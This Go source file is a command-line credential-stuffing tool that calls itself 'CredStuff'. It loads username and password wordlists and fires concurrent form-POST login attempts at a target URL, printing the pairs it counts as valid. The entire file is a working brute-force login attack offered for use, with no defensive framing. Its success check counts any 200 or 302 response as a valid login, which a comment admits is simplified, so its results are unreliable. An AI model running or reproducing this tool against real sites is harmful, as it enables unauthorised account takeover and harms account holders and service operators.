package main

import (
	"bufio"
	"fmt"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"

	"github.com/spf13/cobra"
)

var (
	target   string
	userlist string
	passlist string
	threads int
	verbose bool
)

func main() {
	rootCmd := &cobra.Command{
		Use:   "credstuff",
		Short: "Credential stuffing tool",
		Run:   runStuff,
	}
	rootCmd.Flags().StringVarP(&target, "target", "t", "", "Target URL")
	rootCmd.Flags().StringVarP(&userlist, "users", "u", "", "Username wordlist")
	rootCmd.Flags().StringVarP(&passlist, "passwords", "p", "", "Password wordlist")
	rootCmd.Flags().IntVarP(&threads, "threads", "n", 10, "Concurrent threads")
	rootCmd.Flags().BoolVarP(&verbose, "verbose", "v", false, "Verbose output")
	rootCmd.MarkFlagRequired("target")
	rootCmd.MarkFlagRequired("users")
	rootCmd.Execute()
}

func runStuff(cmd *cobra.Command, args []string) {
	fmt.Printf("🔐 CredStuff v1.0.0\n")
	fmt.Printf("   Target: %s\n", target)
	
	users := loadWordlist(userlist)
	passes := loadWordlist(passlist)
	
	fmt.Printf("   Users: %d\n", len(users))
	fmt.Printf("   Passwords: %d\n", len(passes))
	fmt.Printf("   Total: %d combinations\n\n", len(users)*len(passes))
	
	var mu sync.Mutex
	found := []string{}
	var wg sync.WaitGroup
	sem := make(chan struct{}, threads)
	
	for _, user := range users {
		for _, pass := range passes {
			wg.Add(1)
			go func(u, p string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				
				if testCred(target, u, p) {
					mu.Lock()
					found = append(found, fmt.Sprintf("%s:%s", u, p))
					mu.Unlock()
					fmt.Printf("   ✅ FOUND: %s:%s\n", u, p)
				} else if verbose {
					fmt.Printf("   ❌ Failed: %s:%s\n", u, p)
				}
			}(user, pass)
		}
	}
	
	wg.Wait()
	fmt.Printf("\n📊 Results: %d valid credentials found\n", len(found))
}

func loadWordlist(path string) []string {
	file, err := os.Open(path)
	if err != nil {
		fmt.Printf("   ⚠️  Error opening %s: %v\n", path, err)
		return []string{}
	}
	defer file.Close()
	
	var lines []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		lines = append(lines, strings.TrimSpace(scanner.Text()))
	}
	return lines
}

func testCred(url, user, pass string) bool {
	client := &http.Client{
		Timeout: 10 * time.Second,
	}
	
	// Try form-based login
	formData := fmt.Sprintf("username=%s&password=%s", user, pass)
	req, _ := http.NewRequest("POST", url, strings.NewReader(formData))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	
	// Check for successful login indicators
	// This is a simplified check - real implementations would need 
	// to check for specific success indicators based on the target
	return resp.StatusCode == 200 || resp.StatusCode == 302
}
